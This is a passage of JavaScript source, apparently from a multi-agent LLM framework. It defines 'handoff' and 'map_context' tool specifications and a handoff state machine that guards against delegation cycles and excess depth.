   * the child's answer is the run's final answer and the parent does not
   * speak again. The chain is the cycle guard; maxDepth (the same budget
   * key delegation uses) is the depth guard. Pure so the state machine is
   * testable without a provider. */
  function handoffSpecFor(d, chain) {
    var allowed = d.agents.filter(function (n) { return chain.indexOf(n) < 0; });
    if (!allowed.length) return null;
    var lines = [];
    for (var i = 0; i < allowed.length && lines.length < 16; i++) {
      var rd = REGISTRY[allowed[i]];
      var hint = (rd && rd.when) ? String(rd.when) : '';
      lines.push('- ' + allowed[i] + (hint ? ' — ' + hint : ''));
    }
    var desc = "Transfer control of this task to a specialist agent. Unlike delegate, the specialist's answer becomes the FINAL answer: you will not speak after it. Use it when the remaining work belongs entirely to that specialist.";
    if (lines.length) {
      desc += '\n\nSpecialists:\n' + lines.join('\n');
      if (desc.length > 2400) desc = desc.slice(0, 2400);
    }
    return {
      name: 'handoff',
      description: desc,
      parameters: {
        type: 'object',
        properties: {
          agent: { type: 'string', enum: allowed.slice(), description: 'Which specialist takes over' },
          summary: { type: 'string', description: 'Everything the specialist needs: the goal, what you already learned, and any constraints' },
          reason: { type: 'string', description: 'One line on why control is being transferred' },
        },
        required: ['agent', 'summary'],
      },
    };
  }

  /* Pure state machine: {ok:true,...} or {ok:false, code, error}. */
  function planHandoff(spec) {
    spec = spec || {};
    var from = String(spec.from == null ? '' : spec.from);
    var to = String(spec.to == null ? '' : spec.to);
    var reason = String(spec.reason == null ? '' : spec.reason);
    var chain = Array.isArray(spec.chain) ? spec.chain.map(String) : [];
    var maxDepth = (spec.maxDepth === undefined || spec.maxDepth === null)
      ? 0 : Number(spec.maxDepth);
    if (!to) {
      return { ok: false, code: 'E_HANDOFF_INVALID', error: 'handoff needs a target agent' };
    }
    if (chain.indexOf(to) >= 0) {
      return { ok: false, code: 'E_HANDOFF_CYCLE',
               error: 'handoff cycle: "' + to + '" is already in the chain (' + chain.concat([to]).join(' → ') + ')' };
    }
    if (!(maxDepth > 0) || chain.length >= maxDepth) {
      return { ok: false, code: 'E_BUDGET_DEPTH',
               error: 'handoff depth exceeded (maxDepth=' + maxDepth + ', depth=' + chain.length + ')' };
    }
    return { ok: true, from: from, to: to, reason: reason,
             chain: chain.concat([to]), depth: chain.length + 1 };
  }

  /* map_context tool spec (PLAN-DELEGATE-AWARENESS Move 3) — the
   * model-callable form of agent.mapContext, injected under the same
   * gate as delegate. The executor (execMapContext, inside run) threads
   * parent budgets; this spec only describes the surface. */
  function mapContextSpecFor(d, chain) {
    var allowed = d.agents.filter(function (n) { return chain.indexOf(n) < 0; });
    if (!allowed.length) return null;
    return {
      name: 'map_context',
      description: 'Split a long text into chunks, run a specialist agent over every chunk in parallel, then merge the partial answers into one final answer. Use when a text is too large to process in a single pass (find-everything, summarize-all, extraction over a big blob).',
      parameters: {
        type: 'object',
        properties: {
          context: { type: 'string', description: 'The long text to process' },
          task: { type: 'string', description: 'What to find/extract/summarize in every chunk' },
          agent: { type: 'string', enum: allowed.slice(), description: 'Which sub-agent to run over the chunks (required when more than one specialist exists)' },
          chunk_chars: { type: 'integer', description: 'Chunk size in characters (2000-64000, default 16000)' },
        },
        required: ['context', 'task'],
      },
    };
  }

